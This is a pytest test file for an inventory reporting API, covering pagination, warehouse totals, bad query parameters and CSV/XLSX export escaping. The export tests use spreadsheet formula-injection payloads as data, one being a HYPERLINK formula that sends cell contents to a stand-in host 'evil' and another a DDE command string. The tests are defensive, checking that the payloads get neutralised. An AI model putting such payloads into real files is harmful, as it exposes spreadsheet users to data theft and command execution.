import csv
from decimal import Decimal
from io import StringIO

import pytest
from django.core.management import call_command
from rest_framework.test import APIClient

from apps.accounts.models import User
from apps.catalog.models import Category, Product
from apps.inventory.models import StockLevel
from apps.reports.exports import safe_cell
from apps.warehouses.models import Warehouse


@pytest.fixture
def setup(db):
    call_command("seed_roles")
    boss = User.objects.create_superuser(username="boss", email="boss@example.com", password="Str0ng-pass-word")
    from django.contrib.auth.models import Group

    boss.groups.add(Group.objects.get(name="Super Admin"))
    category = Category.objects.create(name="Hardware", slug="hardware")
    main = Warehouse.objects.create(name="Main", code="MAIN")
    side = Warehouse.objects.create(name="Side", code="SIDE")
    products = [
        Product.objects.create(
            sku=f"SKU{index:03d}",
            name=f"Item {index}",
            category=category,
            cost_price=Decimal("2.50"),
            selling_price=Decimal("4.00"),
            reorder_level=Decimal("5.000"),
        )
        for index in range(25)
    ]
    for index, product in enumerate(products):
        # 0 -> OUT, 1-4 -> LOW (at or below 5), the rest IN_STOCK
        StockLevel.objects.create(product=product, warehouse=main, on_hand=Decimal(index))
    StockLevel.objects.create(product=products[0], warehouse=side, on_hand=Decimal("10.000"))
    api = APIClient()
    api.force_authenticate(user=boss)
    return {"api": api, "main": main, "side": side, "products": products, "category": category}


def test_inventory_report_paginates_in_pages(setup):
    first = setup["api"].get("/api/v1/reports/inventory/")
    assert first.status_code == 200
    assert first.data["count"] == 26
    assert len(first.data["results"]) == 20
    assert first.data["next"] is not None
    second = setup["api"].get("/api/v1/reports/inventory/", {"page": 2})
    assert len(second.data["results"]) == 6
    assert second.data["next"] is None
    skus = [row["sku"] for row in first.data["results"] + second.data["results"]]
    assert len(skus) == 26
    assert first.data["results"][0]["warehouse_code"] == "MAIN"


def test_warehouse_report_aggregates_in_sql(setup):
    response = setup["api"].get("/api/v1/reports/warehouses/")
    assert response.status_code == 200
    rows = {row["code"]: row for row in response.data["results"]}
    main = rows["MAIN"]
    assert main["on_hand"] == "300.000"  # 0 + 1 + ... + 24
    assert main["inventory_value"] == "750.00"
    assert main["out_of_stock"] == 1
    assert main["low_stock"] == 5  # on hand 1..5, reorder level 5
    assert rows["SIDE"] == {
        "code": "SIDE",
        "name": "Side",
        "on_hand": "10.000",
        "inventory_value": "25.00",
        "low_stock": 0,
        "out_of_stock": 0,
    }
    dashboard = setup["api"].get("/api/v1/dashboard/").data
    values = {row["code"]: row["value"] for row in dashboard["stock_value_by_warehouse"]}
    assert values == {"MAIN": "750.00", "SIDE": "25.00"}


@pytest.mark.parametrize(
    "path, params, field",
    [
        ("/api/v1/reports/inventory/", {"warehouse": "abc"}, "warehouse"),
        ("/api/v1/reports/low-stock/", {"product": "1.5"}, "product"),
        ("/api/v1/reports/warehouses/", {"warehouse": "-3"}, "warehouse"),
        ("/api/v1/reports/product-performance/", {"category": "x"}, "category"),
        (
            "/api/v1/reports/purchases/",
            {"created_after": "2024-01-01", "created_before": "2024-02-01", "supplier": "nope"},
            "supplier",
        ),
        ("/api/v1/reports/stock-movements/", {"created_after": "2024-02-30", "created_before": "2024-03-01"}, "created_after"),
        ("/api/v1/reports/sales/", {"created_after": "2024-01-01", "created_before": "2024-13-45"}, "created_before"),
        ("/api/v1/reports/sales/", {"created_after": "2024-01-01T25:99:00", "created_before": "2024-02-01"}, "created_after"),
    ],
)
def test_bad_query_params_are_400_not_500(setup, path, params, field):
    response = setup["api"].get(path, params)
    assert response.status_code == 400, response.content
    assert field in response.data["errors"]


def test_safe_cell_neutralises_formulas_but_keeps_numbers():
    assert safe_cell('=HYPERLINK("http://evil","x")') == '\'=HYPERLINK("http://evil","x")'
    assert safe_cell("+cmd|' /C calc'!A0") == "'+cmd|' /C calc'!A0"
    assert safe_cell("@SUM(A1)") == "'@SUM(A1)"
    assert safe_cell("\tdata") == "'\tdata"
    assert safe_cell("-2+3") == "'-2+3"
    assert safe_cell("-5.000") == "-5.000"
    assert safe_cell("+1.50") == "+1.50"
    assert safe_cell("Bolt") == "Bolt"
    assert safe_cell(7) == 7
    assert safe_cell(None) is None


def test_csv_export_escapes_formula_text(setup):
    product = setup["products"][10]
    product.name = '=HYPERLINK("http://evil/?"&A1,"x")'
    product.save(update_fields=["name"])
    response = setup["api"].get("/api/v1/reports/inventory/export/", {"format": "csv"})
    assert response.status_code == 200
    rows = list(csv.reader(StringIO(response.content.decode())))
    names = [row[1] for row in rows[1:]]
    assert '\'=HYPERLINK("http://evil/?"&A1,"x")' in names
    assert all(not name.startswith("=") for name in names)
    xlsx = setup["api"].get("/api/v1/reports/inventory/export/", {"format": "xlsx"})
    assert xlsx.status_code == 200
    assert xlsx.content[:2] == b"PK"
